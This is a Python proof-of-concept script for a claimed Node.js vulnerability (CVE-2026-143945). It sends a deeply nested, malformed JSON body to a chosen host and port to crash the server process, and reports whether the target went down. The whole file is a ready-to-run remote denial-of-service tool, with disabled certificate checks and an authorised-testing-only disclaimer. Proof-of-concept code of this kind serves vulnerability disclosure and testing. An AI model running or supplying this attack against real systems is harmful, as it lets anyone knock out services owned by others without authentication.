#!/usr/bin/env python3
"""
CVE-2026-143945 — remote trigger (Node.js 26.0.0 .. 26.15.0)

Sends a malformed, deeply nested JSON body to an endpoint that JSON.parses
request bodies. On a vulnerable build the failed parse corrupts process memory;
if the application then reuses that body (echo endpoints, string processing),
the process crashes — a remote, unauthenticated denial of service.

This does NOT achieve code execution and does not attempt to. See ../README.md.

AUTHORISED TESTING ONLY. Use only against systems you own or have written
permission to test.

Usage:
  python3 remote_poc.py <host> <port> [--path /] [--depth 10000]
                        [--tls] [--timeout 10] [--method POST]
                        [--header 'K: V'] [--dry-run]

  --dry-run   send nothing; only compute the payload and print it (size/shape).
"""

import argparse
import socket
import sys
import time


def build_payload(depth: int) -> bytes:
    # '[1,\n' repeated, with a final '1]' that does not close the outer '['.
    # JSON.parse() therefore throws SyntaxError -> the vulnerable error path.
    return (b"[1,\n" * depth) + b"1]"


def connect(host, port, tls, timeout):
    if tls:
        import ssl
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((host, port), timeout=timeout)
        return ctx.wrap_socket(raw, server_hostname=host)
    return socket.create_connection((host, port), timeout=timeout)


def send(host, port, path, payload, tls, timeout, method, headers):
    """Return (ok, detail). ok=False means the connection died (likely a crash)."""
    body = payload
    hdrs = {
        "Host": host,
        "Content-Type": "application/json",
        "Content-Length": str(len(body)),
        "Connection": "close",
        "User-Agent": "cve-2026-143945-poc",
    }
    for h in headers or []:
        k, _, v = h.partition(":")
        hdrs[k.strip()] = v.strip()

    req = f"{method} {path} HTTP/1.1\r\n".encode()
    for k, v in hdrs.items():
        req += f"{k}: {v}\r\n".encode()
    req += b"\r\n" + body

    try:
        sock = connect(host, port, tls, timeout)
    except OSError as e:
        return False, f"connect failed: {e}"

    try:
        sock.settimeout(timeout)
        sock.sendall(req)
        # Read whatever comes back.
        chunks = []
        try:
            while True:
                b = sock.recv(4096)
                if not b:
                    break
                chunks.append(b)
                if sum(len(c) for c in chunks) > 8192:
                    break
        except socket.timeout:
            return True, "no response within timeout (server may be hung)"
        data = b"".join(chunks)
        if not data:
            # Server accepted, then closed/reset without a reply: classic crash.
            return False, "connection closed with no response"
        line = data.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        return True, f"HTTP response: {line!r}"
    except (ConnectionResetError, BrokenPipeError) as e:
        return False, f"connection reset: {e}"
    except socket.timeout:
        return False, "timed out waiting for server"
    finally:
        try:
            sock.close()
        except OSError:
            pass


def main():
    ap = argparse.ArgumentParser(description="CVE-2026-143945 remote trigger")
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("--path", default="/")
    ap.add_argument("--depth", type=int, default=10000,
                    help="nesting depth (>=~7200 required; default 10000)")
    ap.add_argument("--tls", action="store_true")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--method", default="POST")
    ap.add_argument("--header", action="append", default=[],
                    help="extra header, repeatable: --header 'X-Foo: bar'")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    payload = build_payload(args.depth)
    scheme = "https" if args.tls else "http"
    print(f"[*] target  {scheme}://{args.host}:{args.port}{args.path}")
    print(f"[*] payload {len(payload)} bytes, depth {args.depth} "
          f"(shape: '[1,\\n' x {args.depth} + '1]')")

    if args.dry_run:
        print("[*] dry-run: nothing sent")
        return 0

    # One unauthenticated request.
    t0 = time.time()
    ok, detail = send(args.host, args.port, args.path, payload,
                      args.tls, args.timeout, args.method, args.header)
    dt = time.time() - t0

    print(f"[*] request completed in {dt:.2f}s")
    if ok:
        print(f"[+] target RESPONDED  ({detail})")
        print("    -> no crash from this request. The endpoint may not reuse the")
        print("       parsed body, may run a patched build, or a proxy may absorb it.")
        return 0

    print(f"[!] target connection FAILED: {detail}")
    print("    -> consistent with a crash (DoS). Verify the process is gone / restarts.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
